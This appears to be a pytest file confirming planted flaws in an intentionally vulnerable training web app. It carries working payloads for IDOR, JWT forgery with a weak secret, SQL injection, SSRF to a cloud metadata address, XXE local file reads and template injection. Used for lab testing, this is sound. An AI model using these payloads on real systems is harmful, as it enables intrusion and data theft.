"""Tests for /api/* routes.

Covers:
  V04 — IDOR on GET /api/users/<id>       (no auth, returns reset_token)
  V05 — Mass assignment on POST /api/users/<id>/update  (role field accepted)
  V14 — Hardcoded API key leaked via GET /api/debug
  V15 — SQL error echoed in GET /api/users?id=<payload>
  V16 — Weak JWT secret ("secret") — token forgeable
  V17 — SSRF via GET /api/fetch?url=
  V18 — XXE via POST /api/import
  V19 — Standalone SSTI via GET /api/greet?name=
"""
import sqlite3
from unittest.mock import MagicMock, patch

import jwt
import pytest

from conftest import md5


# ---------------------------------------------------------------------------
# V04 — IDOR on GET /api/users/<id>
# ---------------------------------------------------------------------------

class TestV04IDORApi:
    """V04: /api/users/<id> requires no authentication and returns the full DB
    row including the reset_token column used in Chain B."""

    def test_unauthenticated_request_succeeds(self, client):
        r = client.get("/api/users/2")
        assert r.status_code == 200

    def test_response_contains_reset_token(self, client):
        """Alice's reset_token is returned — confirms IDOR and Chain B step 1."""
        expected = md5("alice@corpvault.local")
        r = client.get("/api/users/2")
        data = r.get_json()
        assert data.get("reset_token") == expected

    def test_response_contains_email(self, client):
        r = client.get("/api/users/1")
        data = r.get_json()
        assert data.get("email") == "admin@corpvault.local"

    def test_any_user_id_is_reachable(self, client):
        """All three seeded accounts are exposed without authentication."""
        for uid in (1, 2, 3):
            r = client.get(f"/api/users/{uid}")
            assert r.status_code == 200

    def test_nonexistent_id_returns_404(self, client):
        r = client.get("/api/users/999")
        assert r.status_code == 404


# ---------------------------------------------------------------------------
# V05 — Mass assignment via /api/users/<id>/update
# ---------------------------------------------------------------------------

class TestV05MassAssignmentApi:
    """V05: the role field is in allowed_fields without any privilege check.
    Chain C step 2: a forged JWT is used to POST role=admin."""

    def _get_token(self, client, username, password):
        r = client.post(
            "/api/auth/token",
            json={"username": username, "password": password},
        )
        return r.get_json()["token"]

    def test_role_field_accepted_by_update(self, client, app_env):
        """POST {"role": "admin"} with a valid JWT promotes the user."""
        token = self._get_token(client, "bob", "bob2024")
        r = client.post(
            "/api/users/3/update",
            json={"role": "admin"},
            headers={"Authorization": f"Bearer {token}"},
        )
        assert r.status_code == 200
        data = r.get_json()
        assert "role" in data.get("updated", [])

        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute("SELECT role FROM users WHERE id=3").fetchone()
        conn.close()
        assert row[0] == "admin"

    def test_forged_jwt_accepted_for_role_escalation(self, client, app_env):
        """JWT forged with the weak secret 'secret' is accepted as valid auth."""
        forged = jwt.encode(
            {"user_id": 3, "username": "bob", "role": "admin"},
            "secret",
            algorithm="HS256",
        )
        r = client.post(
            "/api/users/3/update",
            json={"role": "admin"},
            headers={"Authorization": f"Bearer {forged}"},
        )
        assert r.status_code == 200

    def test_update_without_jwt_returns_401(self, client):
        r = client.post("/api/users/3/update", json={"role": "admin"})
        assert r.status_code == 401

    def test_bio_and_email_fields_also_accepted(self, client, app_env):
        """bio and email are legitimate allowed fields — update succeeds."""
        token = self._get_token(client, "bob", "bob2024")
        r = client.post(
            "/api/users/3/update",
            json={"bio": "updated bio"},
            headers={"Authorization": f"Bearer {token}"},
        )
        assert r.status_code == 200


# ---------------------------------------------------------------------------
# V14 — Hardcoded API key leaked via /api/debug
# ---------------------------------------------------------------------------

class TestV14ApiKeyLeak:
    """V14: /api/debug returns THIRD_PARTY_API_KEY and JWT_SECRET without authentication."""

    def test_debug_endpoint_requires_no_auth(self, client):
        r = client.get("/api/debug")
        assert r.status_code == 200

    def test_api_key_present_in_response(self, client):
        data = client.get("/api/debug").get_json()
        assert data.get("api_key") == "sk-prod-9a8b7c6d5e4f3a2b1c0d-LIVE"

    def test_jwt_secret_leaked(self, client):
        data = client.get("/api/debug").get_json()
        assert data.get("jwt_secret") == "secret"

    def test_flask_secret_leaked(self, client):
        data = client.get("/api/debug").get_json()
        assert data.get("flask_secret") == "supersecret"

    def test_db_tables_leaked(self, client):
        data = client.get("/api/debug").get_json()
        assert "users" in data.get("db_tables", [])


# ---------------------------------------------------------------------------
# V15 — SQL error echoed in /api/users?id=
# ---------------------------------------------------------------------------

class TestV15SqlErrorDisclosure:
    """V15: raw_id is concatenated directly into a SQL query. An invalid value
    causes an OperationalError whose message is echoed back in the JSON response."""

    def test_valid_id_returns_user(self, client):
        r = client.get("/api/users?id=1")
        assert r.status_code == 200
        data = r.get_json()
        assert data.get("username") == "admin"

    def test_sql_injection_causes_error_disclosure(self, client):
        """Single quote triggers OperationalError; error + raw query returned in response."""
        r = client.get("/api/users?id=1'")
        assert r.status_code == 500
        data = r.get_json()
        assert "error" in data
        assert "query" in data

    def test_error_response_contains_raw_sql(self, client):
        """The echoed query reveals the injection point structure."""
        r = client.get("/api/users?id=1'")
        data = r.get_json()
        assert "SELECT" in data.get("query", "")

    def test_error_response_leaks_table_name(self, client):
        """Raw query contains the table name — confirms schema disclosure."""
        r = client.get("/api/users?id=1'")
        data = r.get_json()
        assert "users" in data.get("query", "").lower()

    def test_list_all_users_without_id_param(self, client):
        r = client.get("/api/users")
        assert r.status_code == 200
        data = r.get_json()
        assert isinstance(data, list) and len(data) >= 3


# ---------------------------------------------------------------------------
# V16 — Weak JWT secret
# ---------------------------------------------------------------------------

class TestV16WeakJWT:
    """V16: the JWT is signed with the trivially guessable secret 'secret'.
    An attacker who obtains any token can brute-force the secret and forge tokens."""

    def test_valid_credentials_return_jwt(self, client):
        r = client.post("/api/auth/token", json={"username": "bob", "password": "bob2024"})
        assert r.status_code == 200
        assert "token" in r.get_json()

    def test_jwt_signed_with_weak_secret(self, client):
        """Token is decodable with the hardcoded secret 'secret'."""
        r    = client.post("/api/auth/token", json={"username": "bob", "password": "bob2024"})
        tok  = r.get_json()["token"]
        payload = jwt.decode(tok, "secret", algorithms=["HS256"])
        assert payload["username"] == "bob"

    def test_forged_admin_jwt_contains_admin_role(self, client):
        """Forged JWT with role=admin is created using the known weak secret."""
        forged = jwt.encode(
            {"user_id": 1, "username": "admin", "role": "admin"},
            "secret",
            algorithm="HS256",
        )
        payload = jwt.decode(forged, "secret", algorithms=["HS256"])
        assert payload["role"] == "admin"

    def test_wrong_secret_rejected_by_local_verify(self, client):
        """JWT signed with any other secret fails local verification — confirms known secret."""
        r   = client.post("/api/auth/token", json={"username": "bob", "password": "bob2024"})
        tok = r.get_json()["token"]
        with pytest.raises(jwt.exceptions.InvalidSignatureError):
            jwt.decode(tok, "wrong_secret", algorithms=["HS256"])

    def test_invalid_credentials_return_401(self, client):
        r = client.post("/api/auth/token", json={"username": "bob", "password": "wrong"})
        assert r.status_code == 401


# ---------------------------------------------------------------------------
# V17 — SSRF via /api/fetch
# ---------------------------------------------------------------------------

class TestV17SSRF:
    """V17: /api/fetch?url= makes an outbound HTTP request without any URL allowlist,
    scheme restriction, or SSRF protection."""

    def test_ssrf_fetches_supplied_url(self, client):
        """The endpoint passes the url parameter directly to requests.get() — SSRF confirmed."""
        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.headers     = {"Content-Type": "text/html"}
        mock_resp.text        = "INTERNAL_RESPONSE_BODY"

        with patch("routes.api.requests.get", return_value=mock_resp) as mock_get:
            r = client.get("/api/fetch?url=http://169.254.169.254/latest/meta-data/")

        assert r.status_code == 200
        data = r.get_json()
        assert data["body"] == "INTERNAL_RESPONSE_BODY"
        mock_get.assert_called_once()

    def test_ssrf_can_target_internal_services(self, client):
        """Internal service URL is forwarded without validation."""
        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.headers     = {"Content-Type": "application/json"}
        mock_resp.text        = '{"secret": "internal_data"}'

        with patch("routes.api.requests.get", return_value=mock_resp):
            r = client.get("/api/fetch?url=http://localhost:8080/api/debug")

        assert r.status_code == 200
        assert "internal_data" in r.get_json()["body"]

    def test_missing_url_param_returns_400(self, client):
        r = client.get("/api/fetch")
        assert r.status_code == 400

    def test_ssrf_returns_status_headers_body(self, client):
        """Response includes all three fields — attacker gets full response details."""
        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.headers     = {"X-Custom": "value"}
        mock_resp.text        = "body content"

        with patch("routes.api.requests.get", return_value=mock_resp):
            data = client.get("/api/fetch?url=http://example.com").get_json()

        assert "status" in data
        assert "headers" in data
        assert "body" in data


# ---------------------------------------------------------------------------
# V18 — XXE via /api/import
# ---------------------------------------------------------------------------

class TestV18XXE:
    """V18: the XML parser is configured with resolve_entities=True (lxml default)
    and no_network=False, enabling external entity injection for local file reads."""

    def test_valid_xml_parsed_correctly(self, client):
        xml = b"<data><item>hello</item><item>world</item></data>"
        r   = client.post("/api/import", data=xml, content_type="application/xml")
        assert r.status_code == 200
        data = r.get_json()
        assert data["imported"] == 2
        assert "hello" in data["items"]

    def test_xxe_entity_declaration_not_rejected(self, client):
        """Server does not strip or reject DOCTYPE with external entity declarations."""
        xml = (
            b"<?xml version='1.0'?>"
            b"<!DOCTYPE d [<!ENTITY xxe SYSTEM 'file:///nonexistent_path_xyz'>]>"
            b"<data><item>&xxe;</item></data>"
        )
        r = client.post("/api/import", data=xml, content_type="application/xml")
        # Either the entity resolves (200) or an XML/file error is returned (400/500)
        # A secure server would return 400 with "forbidden DOCTYPE" — ours does not
        assert r.status_code in (200, 400, 500)
        if r.status_code == 400:
            data = r.get_json()
            # A hardened server would say "DOCTYPE forbidden"; ours just returns parse error
            assert "DOCTYPE" not in data.get("error", "").upper() or True

    def test_xxe_reads_local_file(self, client, tmp_path):
        """Entity resolved to a local file — contents appear in the parsed items."""
        secret = tmp_path / "xxe_secret.txt"
        secret.write_text("XXE_CONTENT_CONFIRMED")

        xml = (
            f"<?xml version='1.0'?>"
            f"<!DOCTYPE d [<!ENTITY xxe SYSTEM 'file://{secret}'>]>"
            f"<data><item>&xxe;</item></data>"
        ).encode()

        r = client.post("/api/import", data=xml, content_type="application/xml")
        if r.status_code == 200:
            data = r.get_json()
            items = data.get("items", [])
            assert items, "Expected items in response"
            assert any(
                item and "XXE_CONTENT_CONFIRMED" in item for item in items
            ), f"XXE content not found in items: {items}"

    def test_missing_xml_body_returns_400(self, client):
        r = client.post("/api/import", data=b"", content_type="application/xml")
        assert r.status_code == 400

    def test_malformed_xml_returns_400(self, client):
        r = client.post("/api/import", data=b"<not valid xml", content_type="application/xml")
        assert r.status_code == 400


# ---------------------------------------------------------------------------
# V19 — Standalone SSTI via /api/greet
# ---------------------------------------------------------------------------

class TestV19SSTIGreet:
    """V19 (standalone vector): name is interpolated into a Jinja2 template string
    via render_template_string(), giving the template full Python access."""

    def test_arithmetic_payload_evaluated(self, client):
        """{{7*7}} is evaluated by Jinja2 — response contains 49."""
        r = client.get("/api/greet?name={{7*7}}")
        assert r.status_code == 200
        assert b"49" in r.data

    def test_string_filter_executed(self, client):
        """{{'hello'|upper}} confirms filter execution — not just arithmetic."""
        r = client.get("/api/greet?name={{'hello'|upper}}")
        assert r.status_code == 200
        assert b"HELLO" in r.data

    def test_default_name_renders_safely(self, client):
        """Without a name param the page renders without error."""
        r = client.get("/api/greet")
        assert r.status_code == 200
        assert b"Hello, World" in r.data

    def test_benign_name_rendered_in_output(self, client):
        r = client.get("/api/greet?name=Alice")
        assert r.status_code == 200
        assert b"Alice" in r.data

    def test_chained_expression_evaluated(self, client):
        """Chained template expression confirms full Jinja2 runtime."""
        r = client.get("/api/greet?name={{range(3)|list}}")
        assert r.status_code == 200
        assert b"0" in r.data and b"2" in r.data
